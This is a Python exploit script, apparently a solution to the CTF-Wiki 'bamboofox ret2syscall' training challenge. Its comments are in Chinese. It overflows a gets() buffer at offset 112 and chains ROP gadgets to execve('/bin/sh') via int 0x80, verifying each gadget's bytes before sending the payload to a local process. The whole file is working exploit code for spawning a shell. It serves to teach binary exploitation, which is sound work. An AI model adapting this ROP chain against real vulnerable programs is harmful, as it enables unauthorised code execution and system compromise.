#!/usr/bin/env python3
"""
ret2syscall —— 用 ROP gadgets 构造 execve("/bin/sh", NULL, NULL)

程序：bamboofox rop / ret2syscall（CTF-Wiki，i386，静态链接）
保护：Partial RELRO / No canary / NX enabled / No PIE
漏洞：gets(buf) 栈溢出；程序里没有 system()，但 .rodata 有 "/bin/sh"，
      静态链接使得 pop/ret gadget 与 int 0x80 都能在自身代码段找到。

ROP 链：
  pop eax; ret              -> eax = 11 (SYS_execve)
  pop edx; pop ecx; pop ebx -> edx = 0 (envp), ecx = 0 (argv), ebx = &"/bin/sh"
  int 0x80                  -> 进入内核执行 execve
"""

from common import *

OFFSET = 112

POP_EAX_RET = 0x080BB196
POP_EDX_ECX_EBX_RET = 0x0806EB90
INT_0X80 = 0x08049421
BIN_SH = 0x080BE408


def main():
    args = build_parser("ret2syscall exploit").parse_args()
    init()

    elf = ELF(bin_path("ret2syscall"))
    log.info("pop eax; ret            = %#x", POP_EAX_RET)
    log.info("pop edx; pop ecx; pop ebx; ret = %#x", POP_EDX_ECX_EBX_RET)
    log.info("int 0x80                = %#x", INT_0X80)
    log.info("/bin/sh                 = %#x", BIN_SH)

    # 校验 gadget 字节，防止地址抄错
    check(elf.read(POP_EAX_RET, 2) == b"\x58\xc3", "pop eax; ret")
    check(elf.read(POP_EDX_ECX_EBX_RET, 4) == b"\x5a\x59\x5b\xc3", "pop edx; pop ecx; pop ebx; ret")
    check(elf.read(INT_0X80, 2) == b"\xcd\x80", "int 0x80")
    check(elf.read(BIN_SH, 8) == b"/bin/sh\x00", "/bin/sh 字符串")

    payload = flat(
        b"A" * OFFSET,
        p32(POP_EAX_RET), p32(11),          # eax = SYS_execve
        p32(POP_EDX_ECX_EBX_RET),
        p32(0), p32(0), p32(BIN_SH),        # edx=0, ecx=0, ebx=&"/bin/sh"
        p32(INT_0X80),                      # 触发系统调用
    )
    log.info("ROP 链长度 = %d 字节", len(payload))

    p = process(bin_path("ret2syscall"))
    p.recvuntil(b"do?")
    p.sendline(payload)
    return finish(p, args)


if __name__ == "__main__":
    raise SystemExit(0 if main() else 1)
